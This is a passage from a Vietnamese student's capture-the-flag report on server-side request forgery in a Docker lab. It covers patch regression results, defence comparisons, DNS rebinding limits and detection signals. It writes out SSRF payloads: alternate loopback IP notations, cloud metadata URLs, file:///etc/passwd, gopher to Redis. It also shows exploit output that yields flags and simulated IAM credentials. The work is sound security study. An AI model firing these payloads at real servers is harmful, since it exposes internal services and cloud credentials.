| 4 | Khẳng định "không giới hạn scheme" trong comment là **sai** | `requests` không có adapter cho `file://` | Kiểm chứng bằng thực nghiệm, sửa lại comment; bổ sung `file://`/`gopher://` vào nhóm C để chứng minh allowlist scheme chặn được |
| 5 | `test_patch.py` luôn trả exit code 0 | Chạy trong CI không phát hiện được lỗi | Thêm `sys.exit(1)` khi có case fail |
| 6 | Bộ test "PASS" cả khi bản vá chặn tất cả | Không có case nào kiểm URL hợp lệ | Bổ sung nhóm D (false-positive) |
| 7 | Máy host không có `pip` để cài `requests` | `ModuleNotFoundError: No module named 'requests'` | Chạy script trong container đã có sẵn `requests`, mount thư mục `exploits/` vào |

Mục 4 và 6 là hai lỗi **về phương pháp** đáng nhớ nhất: cả hai đều là trường hợp
"bộ test báo xanh nhưng kết luận sai". Nếu chỉ dựa vào việc bộ test PASS, tôi đã
có thể nộp một báo cáo chứa khẳng định kỹ thuật không đúng.

# 6. Kết quả thu được

## 6.1. Tổng hợp kết quả

| Mục tiêu | Kết quả | Bằng chứng |
|---|---|---|
| M1 — Dựng lab | ✅ 3 service `(healthy)` | Phụ lục B.1 |
| M2 — Challenge 1 | ✅ `FLAG1 = FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}` | Mục 5.2, 5.3; Hình 5.1 |
| M3 — Challenge 2 | ✅ `FLAG2 = FLAG{ssrf_pivoting_reached_internal_metadata_service}` + metadata + credentials | Mục 5.4, 5.5; Hình 5.2 |
| M4 — Bản vá chặn root cause | ✅ 16/16 payload tấn công bị chặn 403 | Mục 6.2 |
| M5 — Bản vá không chặn oan | ✅ URL công khai vẫn trả 200 | Mục 6.2 |
| M6 — Chỉ ra hạn chế | ✅ TOCTOU/DNS rebinding | Mục 7.5 |

## 6.2. Kết quả kiểm thử hồi quy (so sánh hai bản)

Chạy **cùng một bộ test** trên hai bản, chỉ khác tham số `--target`. Đây là thiết
kế kiểm thử có **đối chứng** (controlled experiment):

| Nhóm | Số case | Bản LỖ HỔNG (`:5000`) | Bản ĐÃ VÁ (`:5001`) |
|---|---|---|---|
| A — bypass loopback (CH1) | 8 | **1 chặn / 7 lọt** | **8 chặn** |
| B — private & link-local (CH2) | 5 | **0 chặn / 5 lọt** | **5 chặn** |
| C — scheme cấm + credential nhúng | 3 | **1 chặn / 2 lọt** | **3 chặn** |
| D — URL công khai hợp lệ | 1 | 200 (đúng) | **200 (đúng)** |
| **Exit code** | | **1 (FAIL — đúng kỳ vọng)** | **0 (PASS)** |

Hai quan sát đáng chú ý:

1. Ở nhóm A của bản lỗ hổng, **đúng 1/8** payload bị chặn — chính là
   `http://127.0.0.1:...` chứa đúng chuỗi blacklist. Con số này định lượng chính
   xác độ "hiệu quả" của blacklist chuỗi: **12,5%**.
2. Ở nhóm C của bản lỗ hổng, `gopher://127.0.0.1:6379/_INFO` bị chặn **không phải
   nhờ** allowlist scheme, mà nhờ tình cờ chứa chuỗi `127.0.0.1`. Đây là ví dụ
   điển hình của "chặn đúng vì lý do sai" — nếu đổi đích thành
   `gopher://evil.example:6379/` thì sẽ lọt.

Output nguyên văn của bản vá (rút gọn phần thân):

```
[*] Target: http://web-dmz-patched:5000

[*] Nhóm A - bypass loopback (Challenge 1):
    - http://127.1:5000/admin/flag1
        OK (bị chặn) | HTTP 403 | {'error': "URL bị từ chối: IP đích '127.0.0.1' nằm trong dải bị chặn ..."}
    ... (7 case còn lại tương tự)
[*] Nhóm B - truy cập mạng nội bộ / metadata (Challenge 2):
    - http://169.254.169.254/latest/meta-data/
        OK (bị chặn) | HTTP 403 | {'error': "URL bị từ chối: IP đích '169.254.169.254' nằm trong dải bị chặn ..."}
    ... (4 case còn lại tương tự)
[*] Nhóm C - scheme bị cấm và URL có credential nhúng:
    - file:///etc/passwd
        OK (bị chặn) | HTTP 403 | {'error': "URL bị từ chối: Scheme 'file' không được phép"}
    - http://user:pass@example.com/
        OK (bị chặn) | HTTP 403 | {'error': 'URL bị từ chối: URL chứa thông tin đăng nhập nhúng'}
[*] Nhóm D - URL công khai hợp lệ (false-positive): https://example.com
    - https://example.com
        OK (vẫn fetch được) | HTTP 200 | {'content': '<!doctype html><html lang=en>...'}

[+] TẤT CẢ test đạt: payload cũ bị chặn, URL hợp lệ vẫn hoạt động.
    -> Bản vá chặn ĐÚNG mục tiêu, không vô hiệu hoá tính năng.
```

![Hình 6.1 — Kết quả test_patch.py trên bản đã vá](evidence/h6-1-test-patch-pass.png)

*Hình 6.1 — 16 payload tấn công bị chặn 403, URL hợp lệ vẫn trả 200, exit code 0.*

![Hình 6.2 — Negative control trên bản lỗ hổng](evidence/h6-2-test-patch-fail.png)

*Hình 6.2 — Negative control: cùng bộ test trên bản lỗ hổng cho 7/8 payload lọt và exit code 1.*

## 6.3. Kết quả phụ: log phát hiện

Bản vá ghi log mọi lần chặn, tạo dữ liệu cho phần phát hiện:

```
WARNING in app_patched: SSRF bị chặn | ip=172.20.0.2 | url='http://127.1:5000/admin/flag1'
        | lý do=IP đích '127.0.0.1' nằm trong dải bị chặn (private/loopback/link-local)
```

Trong một lần chạy `test_patch.py`, **30 dòng** WARNING đã được sinh ra. Nếu đây
là hệ thống thật, mẫu log này là tín hiệu rõ ràng để bật cảnh báo (xem mục 7.6).

# 7. Phân tích kỹ thuật và phân tích phòng thủ

## 7.1. Vì sao lời giải hoạt động

Cả hai challenge đều dựa trên **một** nguyên nhân duy nhất: ứng dụng phân biệt
"sự vật" bằng **biểu diễn** thay vì bằng **ngữ nghĩa**.

- Challenge 1: so sánh **chuỗi ký tự** (`"127.0.0.1" in url`) thay vì so sánh
  **địa chỉ IP sau khi phân giải**. Cùng một ngữ nghĩa (loopback) có ít nhất
  6 cách biểu diễn; blacklist chỉ chặn đúng 1.
- Challenge 2: kiểm soát truy cập bằng **vị trí mạng** (`internal: true`, không
  map port ra host) thay vì bằng **danh tính**. Khi request được phát ra từ một
  thực thể đã nằm trong vị trí tin cậy, mọi kiểm soát theo vị trí đều bị vô hiệu.

Đây là dạng lỗi rất phổ biến trong thực tế: kiểm tra "có vẻ đúng" nhưng đặt
không đúng tầng trừu tượng. Cùng họ với: `str.replace("<script>", "")` để chống
XSS, hay so sánh mật khẩu bằng `==` thay vì so sánh hằng thời gian.

## 7.2. Điều kiện thành công

| Challenge | Điều kiện bắt buộc | Điều kiện trong lab |
|---|---|---|
| CH1 | (a) Đầu vào chứa URL đầy đủ, kiểm soát được host; (b) bộ lọc không chuẩn hoá/không resolve; (c) có tài nguyên ràng buộc theo IP nguồn | (a) tham số `url`; (b) blacklist chuỗi; (c) `/admin/flag1` |
| CH2 | (a) như trên; (b) máy chủ có route tới mạng đích; (c) đích có dịch vụ **không xác thực**; (d) có cách xác định IP đích | (a) `/fetch`; (b) `web-dmz` dual-homed; (c) `internal-service`; (d) quét dải + banner nhận diện |

Lưu ý quan trọng: điều kiện (c) của CH2 — dịch vụ nội bộ không xác thực — là điều
kiện **phổ biến** trong thực tế, vì các dịch vụ nội bộ thường được thiết kế với
giả định "chỉ máy trong mạng mới gọi tới". Khi SSRF phá vỡ giả định đó, toàn bộ
lớp bảo vệ biến mất cùng lúc.

## 7.3. Tác động và ánh xạ sang tình huống thực

| Kết quả trong lab | Tương đương trong thực tế | Mức nghiêm trọng |
|---|---|---|
| Đọc được `/admin/flag1` từ localhost | Truy cập trang quản trị nội bộ, endpoint debug/metrics, `/actuator` | Cao |
| Quét được dải `172.21.0.0/24` | Network reconnaissance qua một máy bị chiếm | Cao |
| Đọc được `/latest/meta-data/iam/security-credentials/` | Lộ `AccessKeyId`/`SecretAccessKey`/token của IAM role | **Rất cao** (leo thang đặc quyền) |
| `web-dmz-patched` chặn được cả 3 | — | — |

Sự khác biệt giữa "đọc được flag" và "lộ credentials" chính là **bước ngoặt
leo thang**: từ một lỗi đọc dữ liệu trở thành chiếm quyền trên hạ tầng. Vụ
Capital One 2019 [5] là chuỗi đúng như vậy.

## 7.4. So sánh các phương án phòng thủ

| Phương án | Chặn được | Bỏ lọt | False-positive | Chi phí |
|---|---|---|---|---|
| **Blacklist chuỗi** (bản gốc) | `localhost`, `127.0.0.1`, `0.0.0.0` | 6/7 biến thể IP, redirect, DNS rebinding | Thấp, nhưng chặn nhầm `127.0.0.1.` | Thấp |
| **Allowlist hostname** (danh sách domain) | Mọi đích ngoài danh sách | Không phù hợp tính năng "fetch URL bất kỳ" | Cao (tính năng bị hạn chế) | Thấp |
| **Allowlist scheme + resolve & kiểm tra IP** ✅ (đã dùng) | Biến thể IP, mạng nội bộ, metadata, redirect | DNS rebinding trong cửa sổ TOCTOU | Thấp | Trung bình |
| **Egress policy ở tầng network** | Mọi lưu lượng tới RFC1918/`169.254.0.0/16` bất kể ứng dụng | — | Thấp | Trung bình–cao (hạ tầng) |
| **IMDSv2 (hop limit 1)** | SSRF đọc metadata | — | — | Thấp (cấu hình cloud) |

Kết luận: không có phương án nào đủ một mình. Bản vá trong đồ án chọn phương án
thứ 3 vì nó xử lý đúng **root cause ở tầng ứng dụng**, nhưng để triệt để cần
**kết hợp** với phương án 4 và 5 (defense in depth). Đây cũng là khuyến nghị của
OWASP [1].

## 7.5. Hạn chế còn lại của bản vá — cửa sổ TOCTOU / DNS rebinding

Đây là phần **phản biện lại chính lời giải của mình**. Bản vá resolve DNS để kiểm
tra, rồi gọi `requests.get(target_url)` — và `requests` **resolve lại lần nữa**:

```
validate_url()                      requests.get()
     │                                   │
     ├── getaddrinfo("evil.example") → 203.0.113.5 (public, OK)
     │                                   │
     │            ← cửa sổ TOCTOU →      ├── getaddrinfo("evil.example") → 172.21.0.20 (!)
     │                                   │
     └── cho qua                          └── kết nối tới IP nội bộ
```

Nếu kẻ tấn công kiểm soát authoritative DNS của một domain với **TTL = 0**, họ có
thể trả IP công khai ở lần resolve thứ nhất và IP nội bộ ở lần thứ hai. Đây là
kỹ thuật **DNS rebinding**.

Cần đánh giá đúng mức độ: bản vá hiện tại kiểm tra **toàn bộ** IP trong lần
resolve đầu (không chỉ IP đầu tiên), nên kẻ tấn công không thể chỉ "thêm một bản
ghi A nội bộ" — họ buộc phải **thay đổi câu trả lời giữa hai lần resolve**. Điều
này làm giảm xác suất nhưng **không loại bỏ** khả năng.

Hướng khắc phục triệt để (chưa triển khai trong đồ án, ghi lại để mở rộng):

| Cách | Ý tưởng | Lưu ý khi triển khai |
|---|---|---|
| **Pin IP** | Resolve một lần, validate, rồi **kết nối trực tiếp tới IP đã pin** và giữ nguyên header `Host: <hostname gốc>` | Với HTTPS, phải truyền `server_hostname` cho TLS/SNI, nếu không chứng chỉ sẽ không khớp. Cần custom `HTTPAdapter`/`PoolManager` chứ `requests` thuần không hỗ trợ |
| **Egress policy** | Chặn ở tầng mạng mọi lưu lượng từ web tier tới RFC1918 và `169.254.0.0/16` | Không phụ thuộc code; hiệu quả nhất khi web tier không bao giờ cần gọi mạng nội bộ |
| **IMDSv2 + hop limit = 1** | Metadata service yêu cầu session token qua `PUT`; hop limit 1 chặn request bị chuyển tiếp | Chỉ giải quyết nhánh metadata, không giải quyết nhánh dịch vụ nội bộ khác |
| **Resolve một lần duy nhất** | Dùng resolver cache trong tiến trình để `requests` dùng lại đúng IP đã validate | Dễ triển khai, nhưng phải kiểm soát cả IPv6 và tránh cache poisoning |

Kết luận trung thực: **bản vá của tôi xử lý được 16/16 payload đã biết nhưng chưa
triệt để trước DNS rebinding.** Tôi coi đây là hạn chế đã biết, không phải "bản vá
hoàn hảo". Điều này khớp với nguyên tắc của đề bài: phải chứng minh hiểu **vì sao**
lời giải hoạt động, bao gồm cả giới hạn của nó.

## 7.6. Dấu hiệu nhận biết (detection) và giảm thiểu ngoài code

| # | Dấu hiệu | Cách phát hiện | Vì sao đáng tin |
|---|---|---|---|
| 1 | Số lượng log "SSRF bị chặn" tăng đột biến từ một IP nguồn | Đếm `WARNING` theo `remote_addr` / phút | Dò tìm cần nhiều request; người dùng bình thường hiếm khi gửi URL private |
| 2 | Tham số `url` chứa host dạng số/hex/octal (`2130706433`, `0x7f...`, `0177...`) | Regex trên access log | Không có nhu cầu hợp lệ nào dùng dạng này |
| 3 | `url` chứa `169.254.169.254`, `metadata`, `/latest/meta-data` | Regex + WAF rule | Dấu hiệu nhắm trực tiếp IMDS |
| 4 | Lưu lượng outbound từ web tier tới RFC1918 hoặc link-local | VPC Flow Logs / `tcpdump` ở egress | Kiến trúc đúng không cần luồng này |
| 5 | Nhiều truy vấn DNS tới cùng một domain với TTL rất thấp, đáp án thay đổi | DNS query log | Đặc trưng của chuẩn bị DNS rebinding |
| 6 | Thời gian phản hồi của `/fetch` tăng bất thường, nhiều lỗi timeout liên tiếp | Metric p95/p99, tỉ lệ 5xx | Đặc trưng của quét dải IP qua SSRF |

Giảm thiểu triệt để nhất là **không cho web tier có route tới mạng nội bộ** (tách
DMZ thành tầng không có chân internal, dùng một proxy có kiểm soát cho các luồng
cần thiết). Đây là biện pháp kiến trúc, không phải biện pháp code.

# 8. Phần tùy biến và mở rộng do sinh viên thực hiện

Đề bài yêu cầu phần này thể hiện **đóng góp chủ động**, không chỉ tái hiện
challenge. Năm hạng mục dưới đây do tôi tự thiết kế và triển khai:

## 8.1. Bộ kiểm thử hồi quy có đối chứng (đóng góp chính)

Bản gốc của lab chỉ có PoC "lấy được flag". Tôi bổ sung `test_patch.py` theo
thiết kế thực nghiệm có đối chứng:

| Thành phần | Vai trò khoa học |
|---|---|
| 16 payload tấn công (nhóm A–C) | Kiểm **độ nhạy** (sensitivity): bản vá có bắt được tấn công không |
| 1 URL hợp lệ (nhóm D) | Kiểm **độ đặc hiệu** (specificity): bản vá có chặn oan không |
| Exit code 0/1 | Cho phép dùng trong CI, không phụ thuộc đọc output bằng mắt |
| Chạy trên **cả hai** bản | **Negative control**: chứng minh bộ test thực sự phát hiện được lỗi, không phải "PASS vô điều kiện" |

Điểm quan trọng nhất là nhóm D. Một bản vá `return 403` cho mọi request sẽ
"PASS" mọi bộ test chỉ có payload tấn công — nhưng thực chất đã **phá huỷ tính
năng**. Việc bổ sung nhóm D khiến bộ test không thể bị "lừa" theo cách đó.

## 8.2. Triển khai song song hai phiên bản để so sánh

Thay vì sửa `CMD` trong Dockerfile rồi rebuild (cách ban đầu), tôi dựng thêm
service `web-dmz-patched` trên cổng 5001 bằng `command:` override. Lợi ích:

- Hai bản chạy **cùng lúc**, so sánh với **cùng một bộ payload** → loại bỏ biến số
  môi trường (không phải lo "lần chạy trước khác lần chạy sau").
- Có thể chụp screenshot **hai cửa sổ cạnh nhau** làm bằng chứng trực quan.
- Thể hiện đúng yêu cầu Bước 8 của đề bài: quy trình chạy lại được từ đầu.

## 8.3. Scanner tự viết có dừng sớm

Script quét ban đầu là quét tuần tự (`for ip in ...: requests.get(...)`). Tôi
nâng cấp thành đa luồng và **đo được cải thiện định lượng**:

| Phiên bản | Thời gian (worst case) | Ghi chú |
|---|---|---|
| Tuần tự | 254 × 3 s ≈ **12,7 phút** | Không khả thi khi demo |
| Đa luồng, submit tất cả | nhanh nhưng **không dừng sớm** | Vẫn quét hết 254 host |
| Đa luồng, gửi theo lô ✅ | **dừng sau 1–64 host** | Có in ra số host thực tế đã quét |

Đây là ví dụ cho thấy tối ưu hoá cần **đo lường**, không chỉ "thêm thread là
nhanh hơn": phiên bản thứ hai nhanh nhưng vẫn lãng phí, và chỉ phát hiện được vì
tôi in ra tiến độ `n/254`.

## 8.4. Mở rộng khai thác Challenge 2 lên mức "leo thang đặc quyền"

Challenge gốc chỉ yêu cầu lấy `FLAG2` từ `/admin/flag2`. Tôi mở rộng script để
khai thác thêm hai endpoint mô phỏng AWS IMDS:

- `GET /latest/meta-data/` → danh mục metadata
- `GET /latest/meta-data/iam/security-credentials/` → `AccessKeyId`,
  `SecretAccessKey`, `Token` (giả lập)

Mục đích là làm rõ **khoảng cách giữa "đọc flag" và "chiếm quyền"**: flag chỉ là
điểm số, còn credentials là thứ gây thiệt hại thật. Đây là phần kết nối trực tiếp
sang vụ Capital One 2019 [5].

## 8.5. Phân tích phản biện về hạn chế của bản vá

Toàn bộ mục 7.5 là phần tôi tự phản biện: bản vá "16/16 payload bị chặn" **vẫn
chưa triệt để** trước DNS rebinding, kèm bảng so sánh 4 hướng khắc phục và lưu ý
triển khai cụ thể (ví dụ: pin IP làm hỏng TLS/SNI nếu không truyền
`server_hostname`).

## 8.6. Hướng mở rộng tiếp theo (chưa triển khai)

| # | Hướng | Giá trị nếu làm được |
|---|---|---|
| 1 | PoC DNS rebinding thật (DNS server TTL=0 trả 2 IP) chứng minh bản vá vẫn bị bypass | Chuyển phần 7.5 từ lập luận lý thuyết sang **bằng chứng thực nghiệm** |
| 2 | So sánh 3 chiến lược phòng thủ (blacklist / allowlist+resolve / egress policy) bằng số liệu | Bảng kết quả định lượng thay vì bảng phân tích định tính |
| 3 | Thêm SSRF blind (time-based): đích không trả nội dung, phải suy luận qua thời gian phản hồi | Bao phủ nhánh SSRF khó phát hiện hơn nhiều |
| 4 | Dựng IMDSv2 giả lập (yêu cầu `PUT` lấy token) và chứng minh SSRF bị chặn | Thể hiện phòng thủ ở tầng giao thức |

# 9. Đánh giá, hạn chế và bài học rút ra

## 9.1. Điểm mạnh của đồ án

1. **Môi trường tái hiện 100%, một lệnh.** Toàn bộ lab dựng/xoá bằng Docker
   Compose; không phụ thuộc dịch vụ ngoài (trừ test false-positive tuỳ chọn).
2. **Có đối chứng.** Không chỉ có PoC khai thác mà có bản vá, bộ kiểm thử hai
   chiều (tấn công + hợp lệ), và negative control chạy trên bản lỗ hổng.
3. **Kết quả định lượng, không định tính.** Đưa ra được các con số cụ thể: 1/8
   payload bị blacklist chặn (12,5 %), 12,7 phút → vài giây, 16/16 payload bị
   chặn sau vá, 30 dòng log phát hiện.
4. **Phản biện chính lời giải.** Mục 7.5 chỉ ra bản vá vẫn còn lỗ hổng DNS
   rebinding thay vì tuyên bố "đã an toàn".
5. **Sửa được các khẳng định sai.** Phát hiện và sửa hai lỗi về phương pháp
   (comment sai về `file://`; bộ test không có ca false-positive) — những lỗi mà
   nếu bỏ qua sẽ khiến báo cáo sai về mặt kỹ thuật.

## 9.2. Hạn chế

| # | Hạn chế | Mức ảnh hưởng | Hướng khắc phục |
|---|---|---|---|
| 1 | Bản vá chưa triệt để trước DNS rebinding (TOCTOU) | Trung bình | Pin IP khi kết nối + egress policy (mục 7.5) |
| 2 | Chưa có PoC DNS rebinding thực nghiệm | Trung bình | Dựng DNS server TTL=0 (mục 8.6, hạng mục 1) |
| 3 | Chỉ bao phủ SSRF dạng "có phản hồi" (non-blind) | Trung bình | Thêm kịch bản time-based |
| 4 | Dùng Flask dev server, không phải WSGI production | Thấp | Lab chỉ phục vụ học tập, có ghi chú rõ |
| 5 | `internal-service` chạy HTTP, không có TLS | Thấp | Phù hợp mục tiêu mô phỏng IMDS (IMDS dùng HTTP) |
| 6 | Chưa đo được false-positive trên URL thật đa dạng | Thấp | Bổ sung bộ URL test (CDN, redirect hợp lệ, IP public) |

## 9.3. Bài học rút ra

**Về kỹ thuật:**

1. **Blacklist theo chuỗi gần như luôn thất bại.** Cùng một ngữ nghĩa có nhiều
   biểu diễn; muốn chặn đúng phải chuẩn hoá về cùng một dạng chuẩn (ở đây là
   *IP sau khi resolve*) rồi mới so sánh.
2. **Kiểm soát theo vị trí mạng không phải xác thực.** `internal: true`, không
   map port, `remote_addr == 127.0.0.1` — tất cả đều vô hiệu khi kẻ tấn công
   "mượn" được một thực thể đã ở trong vị trí tin cậy.
3. **Vá root cause khác vá triệu chứng.** Thêm một chuỗi vào blacklist là vá
   triệu chứng; chuyển sang allowlist + resolve + kiểm tra IP là vá root cause.
4. **Phòng thủ nhiều lớp là bắt buộc.** Bản vá tầng ứng dụng tốt đến đâu vẫn cần
   egress policy và cấu hình nền tảng (IMDSv2) để bù đắp hạn chế.

**Về phương pháp (quan trọng hơn):**

5. **"Test PASS" không có nghĩa là "kết luận đúng".** Hai lỗi tôi gặp (bộ test
   thiếu ca false-positive; comment khẳng định điều chưa kiểm chứng) đều thuộc
   loại này. Bộ test phải có **cả** ca khẳng định **và** ca phủ định.
6. **Cần negative control.** Chạy bộ test trên bản lỗ hổng để chắc chắn nó
   *có thể* FAIL. Nếu không, một bộ test sai có thể luôn PASS.
7. **Đo lường trước khi tối ưu.** Đa luồng "nhanh hơn" nhưng vẫn lãng phí; chỉ
   phát hiện được nhờ đọc kỹ tiến độ in ra (`254/254`).

## 9.4. Hướng phát triển

Xem mục 8.6. Ưu tiên 1 là PoC DNS rebinding, vì nó sẽ chuyển phần phản biện
(mục 7.5) từ lập luận lý thuyết thành bằng chứng thực nghiệm — giá trị học thuật
cao nhất trong các hạng mục còn lại.

<div class="page-break"></div>

# 10. Kết luận

Đồ án đã hoàn thành hai challenge SSRF có liên hệ chặt chẽ trong cùng một chủ đề,
từ đó rút ra và kiểm chứng một nguyên lý chung: **lỗ hổng xuất hiện khi kiểm tra
an ninh được đặt sai tầng trừu tượng** — so sánh chuỗi thay vì so sánh IP, kiểm
tra vị trí mạng thay vì kiểm tra danh tính.

Giá trị chính của đồ án không nằm ở hai flag, mà ở chuỗi lập luận có kiểm chứng:
dựng môi trường → đặt giả thuyết → kiểm chứng giả thuyết bằng thí nghiệm nhỏ →
khai thác → viết bản vá xử lý root cause → **chứng minh bản vá không chặn oan** →
**tự phản biện để chỉ ra chỗ bản vá còn yếu**. Toàn bộ quá trình đó chạy lại được
bằng một lệnh, đúng yêu cầu về tính tái hiện của đề bài.

Kết quả định lượng: 2/2 challenge khai thác thành công; 16/16 payload tấn công bị
bản vá chặn; URL công khai hợp lệ vẫn hoạt động; và một hạn chế còn lại (DNS
rebinding) được chỉ ra rõ ràng kèm 4 hướng khắc phục cụ thể.

Bài học lớn nhất tôi mang ra được: trong an toàn thông tin, **"đã kiểm thử và
pass" chỉ có giá trị khi bộ kiểm thử có thể fail**. Đây là điều tôi sẽ áp dụng
cho cả các đồ án sau này, không chỉ riêng CTF.

# 11. Tài liệu tham khảo

> Định dạng theo chuẩn **IEEE**. Trước khi nộp, hãy mở lại từng URL để xác nhận
> vẫn truy cập được (một số tài liệu của OWASP/AWS có thể đổi đường dẫn).

[1] OWASP Foundation, "Server-Side Request Forgery Prevention Cheat Sheet," *OWASP
    Cheat Sheet Series*. [Online]. Available:
    https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html

[2] OWASP Foundation, "A10:2021 – Server-Side Request Forgery (SSRF)," *OWASP Top
    10*, 2021. [Online]. Available:
    https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/

[3] MITRE, "CWE-918: Server-Side Request Forgery (SSRF)," *Common Weakness
    Enumeration*. [Online]. Available:
    https://cwe.mitre.org/data/definitions/918.html

[4] PortSwigger, "What is SSRF (Server-Side Request Forgery)?" *Web Security
    Academy*. [Online]. Available: https://portswigger.net/web-security/ssrf

[5] Capital One, "Capital One Announces Data Security Incident," press release,
    Jul. 29, 2019. [Online]. Available:
    https://www.capitalone.com/about/newsroom/capital-one-announces-data-security-incident/

[6] Amazon Web Services, "Use IMDSv2," *Amazon EC2 User Guide*. [Online].
    Available:
    https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html

[7] CTFtime team, "All about CTF (Capture The Flag)." [Online]. Available:
    https://ctftime.org/ctf-what/

[8] Docker Inc., "Networking in Compose," *Docker Docs*. [Online]. Available:
    https://docs.docker.com/compose/how-tos/networking/

[9] T. Berners-Lee, R. Fielding, and L. Masinter, "Uniform Resource Identifier
    (URI): Generic Syntax," IETF RFC 3986, Jan. 2005. [Online]. Available:
    https://www.rfc-editor.org/rfc/rfc3986

[10] Flask, "Logging," *Flask Documentation*. [Online]. Available:
     https://flask.palletsprojects.com/en/stable/logging/

[11] Python Software Foundation, "ipaddress — IPv4/IPv6 manipulation library,"
     *Python 3 Documentation*. [Online]. Available:
     https://docs.python.org/3/library/ipaddress.html

[12] Học liệu học phần UET.CN3124 — An toàn và an ninh mạng, Trường Đại học Công
     nghệ, Đại học Quốc gia Hà Nội.

<div class="page-break"></div>

# 12. Phụ lục

*(Phụ lục không tính vào giới hạn 15 trang nội dung chính.)*

## Phụ lục A — Cấu trúc mã nguồn

```
CTF_SSRF/
├── docker-compose.yml          # 2 network, 3 service, healthcheck
├── README.md
├── .gitignore
├── web-dmz/                    # ứng dụng có lỗ hổng + bản vá
│   ├── Dockerfile
│   ├── requirements.txt        # Flask==3.0.3, requests==2.32.3
│   ├── app.py                  # BẢN LỖ HỔNG (dùng cho demo khai thác)
│   ├── app_patched.py          # BẢN ĐÃ VÁ (allowlist + resolve + check IP)
│   ├── flag1.txt
│   └── templates/index.html
├── internal-service/           # mô phỏng internal admin / cloud metadata service
│   ├── Dockerfile
│   ├── server.py
│   ├── requirements.txt
│   └── flag2.txt
├── exploits/
│   ├── requirements.txt
│   ├── exploit_ch1_bypass.py   # bypass blacklist lấy FLAG1
│   ├── exploit_ch2_scanner.py  # quét đa luồng + metadata + FLAG2
│   └── test_patch.py           # kiểm thử hồi quy 4 nhóm + negative control
└── docs/
    ├── logbook.md              # nhật ký làm việc
    ├── rubric-checklist.md     # ánh xạ rubric + checklist nộp bài
    ├── references.md
    ├── evidence/               # ảnh chụp màn hình, log
    └── report/                 # báo cáo này + CSS + script xuất PDF
```

## Phụ lục B — Log lệnh chi tiết

### B.1. Trạng thái môi trường

```
$ docker compose ps
NAME                IMAGE                          STATUS
internal-service    ctf_ssrf-internal-service      Up (healthy)
web-dmz             ctf_ssrf-web-dmz               Up (healthy)
web-dmz-patched     ctf_ssrf-web-dmz-patched       Up (healthy)
```

### B.2. Challenge 1 — output đầy đủ

```
$ python3 exploits/exploit_ch1_bypass.py --target http://localhost:5000
[*] Target: http://web-dmz:5000
[*] Số payload: 6
[*] Thử lần lượt các payload bypass blacklist...

[-] Payload: http://127.1:5000/admin/flag1
    -> Status: 200, content: {"flag":"FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}"}

============================================================
[+] THÀNH CÔNG với payload: http://127.1:5000/admin/flag1
[+] FLAG1: FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}
============================================================
```

### B.3. Minh chứng payload IPv6 không khả thi trong lab này

```
$ # chạy test_patch.py trên bản LỖ HỔNG, riêng case [::1]
    - http://[::1]:5000/admin/flag1
        FAIL (vẫn lọt qua!) | HTTP 502 | {'error': 'Không thể kết nối tới URL:
        HTTPConnectionPool(host=\'::1\', port=5000): Max retries exceeded with url: ...'}
```

→ Nguyên nhân: `app.run(host="0.0.0.0")` chỉ mở socket `AF_INET`. Kết luận này là
cơ sở để loại payload IPv6 khỏi danh sách exploit (mục 5.3).

### B.4. `test_patch.py` trên bản ĐÃ VÁ (rút gọn — 16/16 case bị chặn)

```
$ python3 exploits/test_patch.py --target http://localhost:5001
[*] Target: http://web-dmz-patched:5000
[*] Payload Challenge 1 sẽ trỏ tới cổng 5000 bên trong container

[*] Nhóm A - bypass loopback (Challenge 1):
    - http://127.0.0.1:5000/admin/flag1   OK (bị chặn) | HTTP 403
    - http://127.1:5000/admin/flag1       OK (bị chặn) | HTTP 403
    - http://0177.0.0.1:5000/admin/flag1  OK (bị chặn) | HTTP 403
    - http://2130706433:5000/admin/flag1  OK (bị chặn) | HTTP 403
    - http://0x7f000001:5000/admin/flag1  OK (bị chặn) | HTTP 403
    - http://0x7f.0x0.0x0.0x1:5000/admin/flag1  OK (bị chặn) | HTTP 403
    - http://127.000.000.1:5000/admin/flag1     OK (bị chặn) | HTTP 403
    - http://[::1]:5000/admin/flag1       OK (bị chặn) | HTTP 403

[*] Nhóm B - truy cập mạng nội bộ / metadata (Challenge 2):
    - http://172.21.0.20:8080/admin/flag2   OK (bị chặn) | HTTP 403
    - http://172.21.0.1:8080/admin/flag2    OK (bị chặn) | HTTP 403
    - http://172.21.0.254:8080/admin/flag2  OK (bị chặn) | HTTP 403
    - http://172.21.0.10:5000/admin/flag1   OK (bị chặn) | HTTP 403
    - http://169.254.169.254/latest/meta-data/  OK (bị chặn) | HTTP 403

[*] Nhóm C - scheme bị cấm và URL có credential nhúng:
    - file:///etc/passwd                    OK (bị chặn) | HTTP 403
    - gopher://127.0.0.1:6379/_INFO          OK (bị chặn) | HTTP 403
    - http://user:pass@example.com/          OK (bị chặn) | HTTP 403

[*] Nhóm D - URL công khai hợp lệ (false-positive): https://example.com
    - https://example.com                    OK (vẫn fetch được) | HTTP 200

[+] TẤT CẢ test đạt: payload cũ bị chặn, URL hợp lệ vẫn hoạt động.
    -> Bản vá chặn ĐÚNG mục tiêu, không vô hiệu hoá tính năng.
$ echo $?
0
```

### B.5. `test_patch.py` trên bản LỖ HỔNG (negative control — kỳ vọng FAIL)

```
$ python3 exploits/test_patch.py --target http://localhost:5000
...
    - http://127.0.0.1:5000/admin/flag1   OK (bị chặn) | HTTP 403   <- chuỗi blacklist
    - http://127.1:5000/admin/flag1       FAIL (vẫn lọt qua!) | HTTP 200 | {"flag":"FLAG{...}"}
    - http://0177.0.0.1:5000/admin/flag1  FAIL (vẫn lọt qua!) | HTTP 200 | {"flag":"FLAG{...}"}
    ... (4 payload biến thể nữa đều 200)
    - http://172.21.0.20:8080/admin/flag2 FAIL (vẫn lọt qua!) | HTTP 200 | {"flag":"FLAG{...}"}
...
[!] Có test FAIL -> cần xem lại app_patched.py (hoặc bạn đang trỏ vào bản lỗ hổng).
$ echo $?
1
```

Đây là **negative control**: nếu bộ test này cũng PASS trên bản lỗ hổng thì nó
vô dụng. Exit code 1 chứng minh bộ test thực sự có khả năng phát hiện lỗi.

### B.6. Log phát hiện SSRF do bản vá sinh ra

```
